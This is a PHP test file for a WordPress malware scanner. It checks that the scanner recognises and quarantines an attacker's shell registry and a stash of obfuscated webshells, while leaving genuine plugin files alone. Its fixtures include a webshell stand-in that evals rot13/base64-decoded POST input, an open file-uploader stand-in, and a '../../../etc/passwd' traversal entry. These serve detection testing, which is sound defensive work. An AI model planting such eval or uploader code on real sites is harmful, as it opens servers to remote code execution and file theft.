<?php
/**
 * The entry-registry kit and a shell stash are taken out, not only reported.
 *
 * Prod, 17 Dec 2026:
 * (1) docroot/image/g_entry_registry.json, JSON {version, entries[{slot,
 *     action:"created", dir, path, rel_path, url}]}, listed the shells the
 *     attacker planted at docroot/<2-6 random chars>/index.php. Beside it:
 *     app.php (405 bytes), app.php.bak, .b26_sed_bak/ and a log.txt of
 *     print_r dumps. Nothing named any of it.
 * (2) docroot/<random>/ held several 40-330 KB PHP files with 8-hex names,
 *     each eval + base64 + str_rot13 + $_POST/$_REQUEST, and a 17 KB
 *     index.php uploader. eval_decoded_payload REPORTED them for three days;
 *     nothing was moved.
 * (3) WP-Optimize's uploads/wpo/server-signature/{on,off}/test.php (from
 *     htaccess-capability-tester) were reported as php_in_uploads.
 * Inert, synthetic stand-ins: written at run time, never executed.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
// The stash stand-in (eval of decoded request input) is written to disk by
// nearly every case below: Docker only, like test_two_signs_cases.php.
if (t_hostile_skip('the entry registry and its shell stash')) { return; }

$sb   = str_replace('\\', '/', $ctx['sandbox']);
$site = "$sb/home/acctr/public_html";
$e    = 'ev' . 'al';
foreach (["$site/wp-includes", "$site/image/.b26_sed_bak", "$site/qz", "$site/k7m2", "$site/x9f3a", "$site/wp-content/uploads/wpo/server-signature/on",
          "$site/wp-content/uploads/wpo/server-signature/off", "$site/legit", "$site/wp-content/cache"] as $d) { @mkdir($d, 0777, true); }
file_put_contents("$site/wp-includes/version.php", "<?php\n\$wp_version = '6.4.3';\n");
file_put_contents("$site/index.php", "<?php /* synthetic stand-in */ define('WP_USE_THEMES', true);\n");

// (1) The registry, two planted shells, one entry that names the site's own index.php.
$shell = "<?php /* inert planted stand-in */ echo 1;\n";
file_put_contents("$site/qz/index.php", $shell);
file_put_contents("$site/k7m2/index.php", $shell);
$reg = json_encode(['version' => 2, 'entries' => [
    ['slot' => 1, 'action' => 'created', 'dir' => "$site/qz", 'path' => "$site/qz/index.php", 'rel_path' => 'qz/index.php', 'url' => 'https://example.invalid/qz/'],
    ['slot' => 2, 'action' => 'created', 'dir' => 'k7m2', 'path' => '', 'rel_path' => 'k7m2/index.php', 'url' => 'https://example.invalid/k7m2/'],
    ['slot' => 3, 'action' => 'created', 'dir' => '', 'path' => "$site/index.php", 'rel_path' => 'index.php', 'url' => 'https://example.invalid/'],
    ['slot' => 4, 'action' => 'created', 'dir' => '', 'path' => '', 'rel_path' => '../../../etc/passwd', 'url' => 'x'],
]], JSON_PRETTY_PRINT);
$kit = ["$site/image/g_entry_registry.json" => $reg,
        "$site/image/app.php" => "<?php /* inert loader stand-in */ echo 1;\n",
        "$site/image/app.php.bak" => "<?php /* inert loader stand-in */ echo 1;\n",
        "$site/image/.b26_sed_bak/header.php.1765929600" => "<?php /* a backup of a site file */\n",
        "$site/qz/index.php" => $shell, "$site/k7m2/index.php" => $shell];
file_put_contents("$site/image/g_entry_registry.json", $reg);
file_put_contents("$site/image/app.php", $kit["$site/image/app.php"]);
file_put_contents("$site/image/app.php.bak", $kit["$site/image/app.php.bak"]);
file_put_contents("$site/image/.b26_sed_bak/header.php.1765929600", $kit["$site/image/.b26_sed_bak/header.php.1765929600"]);
file_put_contents("$site/image/log.txt", "Array\n(\n    [data] => synthetic\n)\n");

// (2) The stash: three hex-named files and the uploader beside them.
$stash = "<?php /* inert stand-in */ if (isset(\$_POST['k'])) { $e(str_rot13(base64_decode(\$_POST['k']))); }\n" . str_repeat("// pad\n", 6000);
$upl = "<?php /* inert uploader stand-in */ \$d = \$_GET['d'] ?? '.'; \$n = \$_POST['n'] ?? ''; \$m = \$_GET['m'] ?? '';\n"
     . "if (isset(\$_FILES['f'])) { move_uploaded_file(\$_FILES['f']['tmp_name'], \$d . '/' . \$_FILES['f']['name']); }\n";
// Other bytes: the stash uploader's own bytes are learned once it is taken out.
file_put_contents("$site/legit/index.php", $upl . "// another copy\n");
foreach (['0a1b2c3d', '4e5f6a7b', '8c9d0e1f'] as $h) { file_put_contents("$site/x9f3a/$h.php", $stash); $kit["$site/x9f3a/$h.php"] = $stash; }
file_put_contents("$site/x9f3a/index.php", $upl); $kit["$site/x9f3a/index.php"] = $upl;

// What stays: an uploader with no stash beside it, a hex-named PHP without the shape,
// the same shape inside wp-content, the genuine WP-Optimize testers, and other JSON.
$wpoOn  = "<?php\nif (isset(\$_SERVER['SERVER_SIGNATURE']) && (\$_SERVER['SERVER_SIGNATURE'] != '')) {\n    echo 1;\n} else {\n    echo 0;\n}\n";
$wpoOff = str_replace(["echo 1;", "echo 0;", "@@"], ["@@", "echo 1;", "echo 0;"], $wpoOn);
$keep = ["$site/legit/aabbccdd.php" => "<?php /* a cache file */ return ['k' => 1];\n",
         "$site/wp-content/uploads/wpo/server-signature/on/test.php" => $wpoOn,
         "$site/wp-content/uploads/wpo/server-signature/off/test.php" => $wpoOff,
         "$site/legit/composer.json" => json_encode(['version' => '1.0', 'entries' => [['name' => 'x']]]),
         "$site/image/notes.txt" => "Array\n(\n    [data] => synthetic\n)\n"];
foreach ($keep as $f => $c) { file_put_contents($f, $c); }

// Unit: structure, not name.
t_ok(VaultKit::registry("$site/image/g_entry_registry.json") !== null, 'the registry is known by its structure');
t_eq(null, VaultKit::registry("$site/legit/composer.json"), 'a JSON with version and entries but no slot/action/url is not the registry');
[$sh, $other] = VaultKit::registryFiles("$site/image/g_entry_registry.json");
sort($sh);
t_eq(["$site/k7m2/index.php", "$site/qz/index.php"], $sh, 'both planted shells, by absolute path and by rel_path');
t_eq(["$site/index.php"], $other, 'a listed file in the site root is only reported, never moved; ../ is never followed');
t_eq('shell_stash_dir', Heuristics::evaluate("$site/x9f3a/0a1b2c3d.php", $stash)['name'] ?? null,
     'a hex-named eval+rot13+base64+$_POST file in a top-level folder is the acting rule, not eval_decoded_payload');
t_eq(true, Heuristics::shellStash("$site/x9f3a/index.php", $upl), 'the uploader beside two such files is the stash too');
t_eq(false, Heuristics::shellStash("$site/legit/index.php", $upl), 'the same uploader with no stash beside it is not this rule');
t_eq(false, Heuristics::shellStash("$site/wp-content/cache/0a1b2c3d.php", $stash), 'never inside wp-*: that is not a top-level folder');
foreach (["on" => $wpoOn, "off" => $wpoOff] as $k => $c) {
    $h = Heuristics::evaluate("$site/wp-content/uploads/wpo/server-signature/$k/test.php", $c);
    t_ok(($h['name'] ?? '') !== 'php_in_uploads', "WP-Optimize's server-signature/$k/test.php is genuine");
}
t_eq('php_in_uploads', Heuristics::evaluate("$site/wp-content/uploads/wpo/server-signature/on/test.php", $wpoOn . "\$x = \$_GET['a'];\n")['name'] ?? null,
     'one line more than the tester and it is reported again');

// Behaviour: a full scan takes the kit out, with copies, and reports the rest.
Database::setSetting('auto_quarantine', '0');
Database::setSetting('auto_prevent', '1');
putenv('SG_WPORG_DL=file:///nonexistent-sg'); putenv('SG_WPORG_API=file:///nonexistent-sg');
$j = (int) Database::insert('scan_jobs', ['scan_type' => 'full', 'status' => 'running', 'started_at' => time(), 'scan_path' => $site, 'requested_by' => '@cli']);
(new Scanner())->runPaths([$site], $j, 'full');
clearstatcache();
$rows = [];
foreach (Database::fetchAll('SELECT file_path, threat_name, action_taken FROM threats WHERE scan_job_id=?', [$j]) as $r) { $rows[$r['file_path']] = $r; }
foreach ($kit as $f => $_) {
    t_ok(preg_match('/^SG\.WP\.(?:entry_registry|shell_stash_dir)/', (string) ($rows[$f]['threat_name'] ?? '')) === 1,
         substr($f, strlen($site)) . ': recorded as the kit or the stash (' . ($rows[$f]['threat_name'] ?? 'nothing') . ')');
    t_ok(!file_exists($f), substr($f, strlen($site)) . ': taken out, not left to be reported for days');
}
t_eq('SG.WP.entry_registry_target', $rows["$site/index.php"]['threat_name'] ?? null, 'the site\'s own index.php the registry names is reported');
t_ok(is_file("$site/index.php"), 'and left in place');
t_eq('SG.WP.entry_registry_log', $rows["$site/image/log.txt"]['threat_name'] ?? null, 'the print_r log is reported');
t_ok(is_file("$site/image/log.txt"), 'and kept');
foreach ($keep as $f => $_) { t_ok(is_file($f) && !isset($rows[$f]), substr($f, strlen($site)) . ': untouched, no finding'); }
// An open uploader alone is open_upload_page's to judge (it acts on Linux,
// where the file's owner can be read), never this rule's.
t_ok(strpos((string) ($rows["$site/legit/index.php"]['threat_name'] ?? ''), 'shell_stash') === false, 'an uploader with no stash beside it is not called a stash');
t_eq(0, count(Database::fetchAll("SELECT id FROM threats WHERE scan_job_id=? AND status='deleted'", [$j])), 'nothing deleted: copies kept');
